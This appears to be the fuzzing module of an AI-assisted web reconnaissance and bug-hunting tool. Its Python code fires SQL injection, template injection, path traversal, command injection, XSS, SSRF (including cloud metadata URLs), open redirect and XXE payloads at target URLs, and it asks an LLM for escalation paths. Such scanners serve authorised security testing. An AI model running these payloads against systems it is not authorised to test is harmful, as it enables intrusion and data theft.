"""
ReconMind — Phase 4: Intelligent Fuzzing
Standard + Thorough OWASP fuzzing. Covers all injection types deeply.
"""

import json
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

import httpx

from .base import BaseModule, HuntContext
from ..core.tool_runner import ToolRunner
from ..llm.manager import LLMManager


class FuzzModule(BaseModule):
    name = "fuzz"

    async def execute(self, ctx: HuntContext, runner: ToolRunner, llm: LLMManager) -> HuntContext:
        self.log("Starting intelligent fuzzing...", "bold")

        if not ctx.parameters and not ctx.endpoints:
            self.log("No parameters or endpoints to fuzz. Skipping.", "yellow")
            return ctx

        # ── 1. AI-Guided Target Selection ──
        self.log_tool("AI target selection", "running")
        fuzz_targets = await self._ai_select_targets(ctx, llm)
        self.log_tool("AI target selection", "done")
        self.log(f"AI selected {len(fuzz_targets)} high-value fuzz targets")

        # ── 2. XSS Fuzzing (dalfox) ──
        xss_urls = [t for t in fuzz_targets if t.get("type") in ("xss", "all")]
        if xss_urls:
            self.log_tool(f"dalfox (XSS on {len(xss_urls)} targets)", "running")
            urls_file = runner.save_output("fuzz/xss_targets.txt",
                                            "\n".join([t["url"] for t in xss_urls]))
            result = await runner.run(
                "dalfox",
                ["file", str(urls_file), "--silence", "--no-color", "--format", "json",
                 "--timeout", "10", "--worker", "20", "--skip-bav"],
                parse_json=True, timeout=600,
            )
            if result.success and result.parsed_data:
                for finding in result.parsed_data:
                    if finding.get("type") in ["V", "verified"]:
                        ctx.vulnerabilities.append({
                            "source": "dalfox",
                            "name": "Cross-Site Scripting (XSS)",
                            "severity": "medium",
                            "host": finding.get("data", ""),
                            "type": finding.get("type", ""),
                            "payload": finding.get("payload", ""),
                            "param": finding.get("param", ""),
                            "description": f"Reflected XSS via parameter: {finding.get('param', '')}",
                        })
                self.log_found(
                    len([f for f in result.parsed_data if f.get("type") in ["V", "verified"]]),
                    "verified XSS"
                )
                self.log_tool("dalfox", "done")
            else:
                self.log_tool("dalfox", "fail" if result.error and "not found" not in result.error else "skip")

        # ── 3. SQLi Detection ──
        sqli_urls = [t for t in fuzz_targets if t.get("type") in ("sqli", "all")]
        if sqli_urls:
            self.log_tool("SQLi detection", "running")
            sqli_findings = await self._check_sqli(sqli_urls, ctx)
            if sqli_findings:
                ctx.vulnerabilities.extend(sqli_findings)
                self.log_found(len(sqli_findings), "potential SQLi")
            self.log_tool("SQLi detection", "done")

        # ── 4. SSTI Detection ──
        ssti_urls = [t for t in fuzz_targets if t.get("type") in ("ssti", "all")]
        if ssti_urls:
            self.log_tool("SSTI detection", "running")
            ssti_findings = await self._check_ssti(ssti_urls)
            if ssti_findings:
                ctx.vulnerabilities.extend(ssti_findings)
                self.log_found(len(ssti_findings), "potential SSTI")
            self.log_tool("SSTI detection", "done")

        # ── 5. LFI/Path Traversal ──
        lfi_urls = [t for t in fuzz_targets if t.get("type") in ("lfi", "all")]
        if lfi_urls:
            self.log_tool("LFI detection", "running")
            lfi_findings = await self._check_lfi(lfi_urls)
            if lfi_findings:
                ctx.vulnerabilities.extend(lfi_findings)
                self.log_found(len(lfi_findings), "potential LFI")
            self.log_tool("LFI detection", "done")

        # ══════════════════════════════════════════
        # THOROUGH MODE — Extra deep fuzzing
        # ══════════════════════════════════════════
        if ctx.thorough_mode:
            self.log("\n[bold red]═══ THOROUGH FUZZING — FULL OWASP COVERAGE ═══[/]")

            # Time-based blind SQLi
            self.log_tool("Blind SQLi (time-based)", "running")
            blind_sqli = await self._check_blind_sqli_time(sqli_urls[:15])
            if blind_sqli:
                ctx.vulnerabilities.extend(blind_sqli)
                self.log_found(len(blind_sqli), "blind SQLi (time-based)")
            self.log_tool("Blind SQLi (time-based)", "done")

            # Boolean-based blind SQLi
            self.log_tool("Blind SQLi (boolean-based)", "running")
            bool_sqli = await self._check_blind_sqli_boolean(sqli_urls[:15])
            if bool_sqli:
                ctx.vulnerabilities.extend(bool_sqli)
                self.log_found(len(bool_sqli), "blind SQLi (boolean)")
            self.log_tool("Blind SQLi (boolean-based)", "done")

            # Command injection
            cmdi_urls = [t for t in fuzz_targets if t.get("type") in ("cmdi", "all")]
            if cmdi_urls:
                self.log_tool("Command Injection", "running")
                cmdi_findings = await self._check_command_injection(cmdi_urls[:15])
                if cmdi_findings:
                    ctx.vulnerabilities.extend(cmdi_findings)
                    self.log_found(len(cmdi_findings), "command injection")
                self.log_tool("Command Injection", "done")

            # Thorough XSS — DOM-based, stored indicators
            self.log_tool("Thorough XSS (DOM + contexts)", "running")
            thorough_xss = await self._check_thorough_xss(xss_urls[:20])
            if thorough_xss:
                ctx.vulnerabilities.extend(thorough_xss)
                self.log_found(len(thorough_xss), "additional XSS findings")
            self.log_tool("Thorough XSS", "done")

            # SSRF with actual verification attempts
            ssrf_urls = [t for t in fuzz_targets if t.get("type") in ("ssrf", "all")]
            if ssrf_urls:
                self.log_tool("SSRF verification", "running")
                ssrf_findings = await self._check_ssrf_thorough(ssrf_urls[:15])
                if ssrf_findings:
                    ctx.vulnerabilities.extend(ssrf_findings)
                    self.log_found(len(ssrf_findings), "SSRF findings")
                self.log_tool("SSRF verification", "done")

            # Open redirect verification
            self.log_tool("Open Redirect verification", "running")
            redirect_findings = await self._check_open_redirect(ctx.parameters[:30])
            if redirect_findings:
                ctx.vulnerabilities.extend(redirect_findings)
                self.log_found(len(redirect_findings), "open redirects")
            self.log_tool("Open Redirect verification", "done")

            # XXE on XML endpoints
            self.log_tool("XXE check", "running")
            xxe_findings = await self._check_xxe(ctx)
            if xxe_findings:
                ctx.vulnerabilities.extend(xxe_findings)
                self.log_found(len(xxe_findings), "XXE indicators")
            self.log_tool("XXE check", "done")

        # ── AI Fuzz Analysis ──
        self.log_tool("AI fuzz analysis", "running")
        try:
            new_vulns = [v for v in ctx.vulnerabilities if v.get("source", "").startswith(
                ("dalfox", "sqli", "ssti", "lfi", "cmdi", "ssrf", "xss", "blind", "redirect", "xxe")
            ) or v.get("source", "").endswith("-check")]
            analysis = await llm.analyze_security(
                f"Fuzzing results ({len(new_vulns)} findings):\n{json.dumps(new_vulns[:25], indent=2)}\n\n"
                f"Technologies: {json.dumps(dict(list(ctx.technologies.items())[:10]), indent=2)}",
                "Analyze fuzzing results:\n"
                "1. Which findings are valid vs false positives?\n"
                "2. Escalation paths (XSS → ATO, SQLi → data exfil)?\n"
                "3. Manual payloads to try next?\n"
                "4. Blind injection points for OOB techniques?",
            )
            ctx.ai_observations.append({"phase": "fuzz", "analysis": analysis})
            self.log_tool("AI fuzz analysis", "done")
        except Exception as e:
            self.log(f"AI analysis skipped: {e}", "dim")

        runner.save_json("fuzz/fuzz_results.json", [v for v in ctx.vulnerabilities if "fuzz" in str(v.get("source", "")) or v.get("source", "").startswith(("dalfox", "sqli", "ssti", "lfi", "cmdi", "blind", "xss", "ssrf", "redirect", "xxe"))])
        return ctx

    # ══════════════════════════════════════════════════
    # STANDARD CHECKS
    # ══════════════════════════════════════════════════

    async def _ai_select_targets(self, ctx: HuntContext, llm: LLMManager) -> list:
        sample_params = ctx.parameters[:50]
        sample_endpoints = ctx.endpoints[:30]
        try:
            resp = await llm.query(
                f"""Select best targets for fuzzing. For each, specify vuln type.
Parameterized URLs:\n{chr(10).join(sample_params[:30])}
API Endpoints:\n{chr(10).join(sample_endpoints[:20])}
Technologies: {json.dumps(dict(list(ctx.technologies.items())[:5]), indent=2)}

Respond JSON: {{"targets": [{{"url": "...", "type": "xss|sqli|ssti|ssrf|lfi|cmdi|all", "reason": "..."}}]}}

Prioritize: user input params, dynamic content, technology-specific weaknesses.""",
                json_mode=True,
            )
            data = json.loads(resp)
            return data.get("targets", [])
        except Exception:
            targets = []
            for url in ctx.parameters[:30]:
                url_lower = url.lower()
                fuzz_type = "all"
                if any(p in url_lower for p in ["search", "q=", "query", "name"]):
                    fuzz_type = "xss"
                elif any(p in url_lower for p in ["id=", "uid=", "item=", "order="]):
                    fuzz_type = "sqli"
                elif any(p in url_lower for p in ["file=", "path=", "page=", "include="]):
                    fuzz_type = "lfi"
                elif any(p in url_lower for p in ["url=", "redirect=", "next=", "dest="]):
                    fuzz_type = "ssrf"
                elif any(p in url_lower for p in ["cmd=", "exec=", "ping="]):
                    fuzz_type = "cmdi"
                targets.append({"url": url, "type": fuzz_type})
            return targets

    async def _check_sqli(self, targets: list, ctx: HuntContext) -> list:
        """Error-based SQLi detection."""
        findings = []
        sqli_errors = [
            "sql syntax", "mysql_", "ORA-", "PostgreSQL", "SQLite",
            "unclosed quotation", "ODBC", "Microsoft SQL", "syntax error",
            "query failed", "pg_query", "mysql_fetch",
        ]

        async with httpx.AsyncClient(timeout=15, verify=False, follow_redirects=True) as client:
            for target in targets[:20]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    test_payloads = [
                        f"{params[param_name][0]}'",
                        f"{params[param_name][0]}\"",
                        f"{params[param_name][0]}'--",
                    ]
                    for payload in test_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)
                            body = resp.text.lower()
                            if any(err in body for err in sqli_errors):
                                findings.append({
                                    "source": "sqli-error",
                                    "name": "SQL Injection (Error-Based)",
                                    "severity": "critical",
                                    "host": url,
                                    "param": param_name,
                                    "payload": payload,
                                    "description": f"SQL error triggered in parameter '{param_name}'",
                                })
                                break
                        except Exception:
                            continue
        return findings

    async def _check_ssti(self, targets: list) -> list:
        findings = []
        ssti_payloads = [
            ("{{7*7}}", "49"), ("${7*7}", "49"), ("#{7*7}", "49"),
            ("<%= 7*7 %>", "49"), ("{{7*'7'}}", "7777777"),
        ]
        async with httpx.AsyncClient(timeout=10, verify=False, follow_redirects=True) as client:
            for target in targets[:15]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                for param_name in params:
                    for payload, expected in ssti_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)
                            if expected in resp.text and payload not in resp.text:
                                findings.append({
                                    "source": "ssti-check",
                                    "name": "Server-Side Template Injection (SSTI)",
                                    "severity": "critical",
                                    "host": url, "param": param_name,
                                    "payload": payload,
                                    "description": f"Template expression evaluated: {payload} → {expected}",
                                })
                                break
                        except Exception:
                            continue
        return findings

    async def _check_lfi(self, targets: list) -> list:
        findings = []
        lfi_payloads = [
            ("../../../etc/passwd", "root:x:"),
            ("....//....//....//etc/passwd", "root:x:"),
            ("/etc/passwd", "root:x:"),
            ("..\\..\\..\\windows\\win.ini", "[fonts]"),
        ]
        async with httpx.AsyncClient(timeout=10, verify=False, follow_redirects=True) as client:
            for target in targets[:15]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)
                for param_name in params:
                    for payload, indicator in lfi_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)
                            if indicator in resp.text:
                                findings.append({
                                    "source": "lfi-check",
                                    "name": "Local File Inclusion (LFI)",
                                    "severity": "high",
                                    "host": url, "param": param_name, "payload": payload,
                                    "description": f"File read confirmed via '{param_name}'",
                                })
                                break
                        except Exception:
                            continue
        return findings

    # ══════════════════════════════════════════════════
    # THOROUGH MODE — DEEP CHECKS
    # ══════════════════════════════════════════════════

    async def _check_blind_sqli_time(self, targets: list) -> list:
        """Time-based blind SQLi — the real deal. Uses WAITFOR/SLEEP."""
        findings = []
        time_payloads = [
            ("' OR SLEEP(5)-- -", 5),
            ("' WAITFOR DELAY '0:0:5'-- -", 5),
            ("'; SELECT SLEEP(5)-- -", 5),
            ("' OR pg_sleep(5)-- -", 5),
            ("1' AND (SELECT 1 FROM (SELECT SLEEP(5))A)-- -", 5),
        ]

        async with httpx.AsyncClient(timeout=20, verify=False, follow_redirects=True) as client:
            for target in targets[:10]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    # First get baseline response time
                    try:
                        start = time.time()
                        await client.get(url)
                        baseline = time.time() - start
                    except Exception:
                        continue

                    for payload, expected_delay in time_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))

                            start = time.time()
                            await client.get(test_url)
                            elapsed = time.time() - start

                            # If response took significantly longer than baseline + expected delay
                            if elapsed >= (baseline + expected_delay - 1):
                                findings.append({
                                    "source": "blind-sqli-time",
                                    "name": "Blind SQL Injection (Time-Based)",
                                    "severity": "critical",
                                    "host": url,
                                    "param": param_name,
                                    "payload": payload,
                                    "description": f"Response delayed by ~{elapsed:.1f}s (baseline: {baseline:.1f}s). "
                                                  f"Confirms time-based blind SQLi.",
                                })
                                break
                        except Exception:
                            continue
        return findings

    async def _check_blind_sqli_boolean(self, targets: list) -> list:
        """Boolean-based blind SQLi — compare true/false responses."""
        findings = []

        async with httpx.AsyncClient(timeout=15, verify=False, follow_redirects=True) as client:
            for target in targets[:10]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    original_val = params[param_name][0]

                    try:
                        # Get normal response
                        resp_normal = await client.get(url)
                        normal_len = len(resp_normal.text)

                        # True condition
                        test_params = {k: v[0] for k, v in params.items()}
                        test_params[param_name] = f"{original_val}' AND '1'='1"
                        true_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                        resp_true = await client.get(true_url)

                        # False condition
                        test_params[param_name] = f"{original_val}' AND '1'='2"
                        false_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                        resp_false = await client.get(false_url)

                        # If true response matches normal and false is different
                        true_len = len(resp_true.text)
                        false_len = len(resp_false.text)

                        if (abs(true_len - normal_len) < 50) and (abs(false_len - normal_len) > 100):
                            findings.append({
                                "source": "blind-sqli-boolean",
                                "name": "Blind SQL Injection (Boolean-Based)",
                                "severity": "critical",
                                "host": url,
                                "param": param_name,
                                "description": f"Response differs: true={true_len}B, false={false_len}B, normal={normal_len}B",
                                "needs_verification": True,
                            })
                    except Exception:
                        continue
        return findings

    async def _check_command_injection(self, targets: list) -> list:
        """OS command injection checks."""
        findings = []
        cmdi_payloads = [
            ("; sleep 5", "time"),
            ("| sleep 5", "time"),
            ("`sleep 5`", "time"),
            ("$(sleep 5)", "time"),
            ("; id", "uid="),
            ("| id", "uid="),
            ("; cat /etc/hostname", "content"),
        ]

        async with httpx.AsyncClient(timeout=20, verify=False, follow_redirects=True) as client:
            for target in targets[:10]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    for payload, check_type in cmdi_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = params[param_name][0] + payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))

                            if check_type == "time":
                                start = time.time()
                                await client.get(test_url)
                                elapsed = time.time() - start
                                if elapsed >= 4.5:
                                    findings.append({
                                        "source": "cmdi-check",
                                        "name": "OS Command Injection (Time-Based)",
                                        "severity": "critical",
                                        "host": url, "param": param_name, "payload": payload,
                                        "description": f"Sleep command executed, response delayed {elapsed:.1f}s",
                                    })
                                    break
                            else:
                                resp = await client.get(test_url)
                                if "uid=" in resp.text and "gid=" in resp.text:
                                    findings.append({
                                        "source": "cmdi-check",
                                        "name": "OS Command Injection",
                                        "severity": "critical",
                                        "host": url, "param": param_name, "payload": payload,
                                        "description": "Command output reflected in response",
                                    })
                                    break
                        except Exception:
                            continue
        return findings

    async def _check_thorough_xss(self, targets: list) -> list:
        """Deep XSS — multiple contexts, DOM-based indicators."""
        findings = []
        xss_payloads = [
            ('<img src=x onerror=alert(1)>', 'onerror=alert'),
            ('" onmouseover="alert(1)"', 'onmouseover='),
            ("javascript:alert(1)", "javascript:alert"),
            ("'-alert(1)-'", "-alert(1)-"),
            ("<svg/onload=alert(1)>", "onload=alert"),
            ("{{constructor.constructor('return this')()}}", "constructor"),
        ]

        async with httpx.AsyncClient(timeout=10, verify=False, follow_redirects=True) as client:
            for target in targets[:15]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    for payload, indicator in xss_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)

                            if indicator in resp.text:
                                findings.append({
                                    "source": "xss-thorough",
                                    "name": f"XSS — Payload reflected in response",
                                    "severity": "medium",
                                    "host": url, "param": param_name, "payload": payload,
                                    "description": f"Payload indicator '{indicator}' found in response body.",
                                    "needs_verification": True,
                                })
                                break
                        except Exception:
                            continue
        return findings

    async def _check_ssrf_thorough(self, targets: list) -> list:
        """SSRF with actual internal URL probing."""
        findings = []
        ssrf_payloads = [
            "http://127.0.0.1",
            "http://localhost",
            "http://169.254.169.254/latest/meta-data/",  # AWS metadata
            "http://[::1]",
            "http://0.0.0.0",
            "http://metadata.google.internal/",  # GCP metadata
        ]

        async with httpx.AsyncClient(timeout=10, verify=False, follow_redirects=True) as client:
            for target in targets[:10]:
                url = target["url"]
                parsed = urlparse(url)
                params = parse_qs(parsed.query)

                for param_name in params:
                    for payload in ssrf_payloads:
                        try:
                            test_params = {k: v[0] for k, v in params.items()}
                            test_params[param_name] = payload
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)

                            # Check for internal content in response
                            indicators = ["ami-id", "instance-id", "local-hostname",
                                         "root:x:", "localhost", "127.0.0.1",
                                         "computeMetadata", "google.internal"]
                            if any(ind in resp.text for ind in indicators):
                                findings.append({
                                    "source": "ssrf-thorough",
                                    "name": "Server-Side Request Forgery (SSRF)",
                                    "severity": "critical",
                                    "host": url, "param": param_name, "payload": payload,
                                    "description": f"Internal content leaked. Payload: {payload}",
                                })
                                break
                        except Exception:
                            continue
        return findings

    async def _check_open_redirect(self, params: list) -> list:
        """Verify open redirects by checking Location header."""
        findings = []
        redirect_keywords = ["redirect", "url", "next", "goto", "return", "dest", "continue", "rurl", "out"]

        async with httpx.AsyncClient(timeout=10, verify=False, follow_redirects=False) as client:
            for url in params[:20]:
                url_lower = url.lower()
                if not any(k in url_lower for k in redirect_keywords):
                    continue

                parsed = urlparse(url)
                params_dict = parse_qs(parsed.query)

                for param_name in params_dict:
                    if any(k in param_name.lower() for k in redirect_keywords):
                        try:
                            test_params = {k: v[0] for k, v in params_dict.items()}
                            test_params[param_name] = "https://evil.com"
                            test_url = urlunparse(parsed._replace(query=urlencode(test_params)))
                            resp = await client.get(test_url)

                            location = resp.headers.get("location", "")
                            if "evil.com" in location:
                                findings.append({
                                    "source": "redirect-check",
                                    "name": "Open Redirect (Verified)",
                                    "severity": "medium",
                                    "host": url, "param": param_name,
                                    "description": f"Redirects to attacker-controlled URL. Location: {location}",
                                })
                        except Exception:
                            continue
        return findings

    async def _check_xxe(self, ctx: HuntContext) -> list:
        """Check XML endpoints for XXE."""
        findings = []

        # Find XML-accepting endpoints from content-type patterns
        xml_endpoints = [e for e in ctx.endpoints if any(
            k in e.lower() for k in ["xml", "soap", "wsdl", "feed", "rss"]
        )]

        if not xml_endpoints:
            return findings

        xxe_payload = '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>'

        async with httpx.AsyncClient(timeout=10, verify=False) as client:
            for endpoint in xml_endpoints[:5]:
                try:
                    resp = await client.post(
                        endpoint,
                        content=xxe_payload,
                        headers={"Content-Type": "application/xml"},
                    )
                    # If we get back something that looks like a hostname
                    if resp.status_code == 200 and len(resp.text.strip()) > 0:
                        findings.append({
                            "source": "xxe-check",
                            "name": "Potential XXE on XML endpoint",
                            "severity": "high",
                            "host": endpoint,
                            "description": "XML endpoint accepts DTD declarations. Needs OOB verification.",
                            "needs_verification": True,
                        })
                except Exception:
                    continue
        return findings
